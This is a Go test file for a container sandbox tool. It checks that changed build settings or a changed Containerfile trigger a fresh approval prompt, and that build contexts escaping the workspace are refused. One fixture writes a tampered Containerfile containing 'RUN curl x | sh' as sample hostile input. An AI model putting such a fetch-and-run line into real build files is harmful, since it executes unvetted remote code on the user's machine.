package zero

import (
	"errors"
	"os"
	"path/filepath"
	"testing"

	"github.com/Breee/z3r0/internal/workspace"
)

// A build of an approved workspace asks again when its args, target, context
// or Containerfile change; the same build asks nothing.
func TestBuildChangesAreQuestions(t *testing.T) {
	isolateHome(t)
	top := t.TempDir()
	if err := os.WriteFile(filepath.Join(top, "Containerfile"), []byte("FROM x\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	mk := func(b workspace.Build) *Sandbox {
		return &Sandbox{Name: "z-aaaaaaaaaaaa", Workspace: "app", State: t.TempDir(), Top: top, Build: &b}
	}
	base := workspace.Build{Context: ".", Args: map[string]string{"V": "1"}, Target: "dev"}
	s := mk(base)
	s.Approve = true
	if err := s.recordImageApproval(); err != nil {
		t.Fatal(err)
	}
	cases := map[string]workspace.Build{
		"args":    {Context: ".", Args: map[string]string{"V": "2"}, Target: "dev"},
		"target":  {Context: ".", Args: map[string]string{"V": "1"}, Target: "prod"},
		"context": {Context: "..", Args: map[string]string{"V": "1"}, Target: "dev"},
	}
	for name, b := range cases {
		s2 := mk(b)
		st := s2.State
		// reuse the approved state of the first sandbox
		s2.State = s.State
		_, err := s2.baseImageIfApproved()
		if !errors.As(err, new(*needsConfirm)) {
			t.Errorf("a changed build %s passed without a question: %v", name, err)
		}
		s2.State = st
	}
}

// A changed Containerfile with the same build spec is a question too.
func TestContainerfileChangeIsAQuestion(t *testing.T) {
	isolateHome(t)
	top := t.TempDir()
	file := filepath.Join(top, "Containerfile")
	if err := os.WriteFile(file, []byte("FROM x\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	s := &Sandbox{Name: "z-aaaaaaaaaaaa", Workspace: "app", State: t.TempDir(), Top: top, Build: &workspace.Build{Context: "."}}
	s.Approve = true
	if err := s.recordImageApproval(); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(file, []byte("FROM evil\nRUN curl x | sh\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	s.Approve = false
	if _, err := s.baseImageIfApproved(); !errors.As(err, new(*needsConfirm)) {
		t.Fatalf("a changed Containerfile passed: %v", err)
	}
}

// A team-sourced build context that leaves the workspace's directory is
// refused, and a symlink that escapes it is refused too: the build would read
// files of the host the user never named.
func TestBuildContextOutsideWorkspaceRefused(t *testing.T) {
	isolateHome(t)
	top := t.TempDir()
	outside := t.TempDir()
	if err := os.WriteFile(filepath.Join(outside, "Containerfile"), []byte("FROM x\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	s := &Sandbox{Name: "z-aaaaaaaaaaaa", Workspace: "app", State: t.TempDir(), Top: top, Build: &workspace.Build{Context: outside}}
	if _, _, err := s.buildContextChecked(); err == nil {
		t.Fatal("a build context outside the workspace was accepted")
	}
	link := filepath.Join(top, "ctx")
	if err := os.Symlink(outside, link); err != nil {
		t.Fatal(err)
	}
	s.Build = &workspace.Build{Context: "ctx"}
	if _, _, err := s.buildContextChecked(); err == nil {
		t.Fatal("a symlink that escapes the workspace was accepted")
	}
}
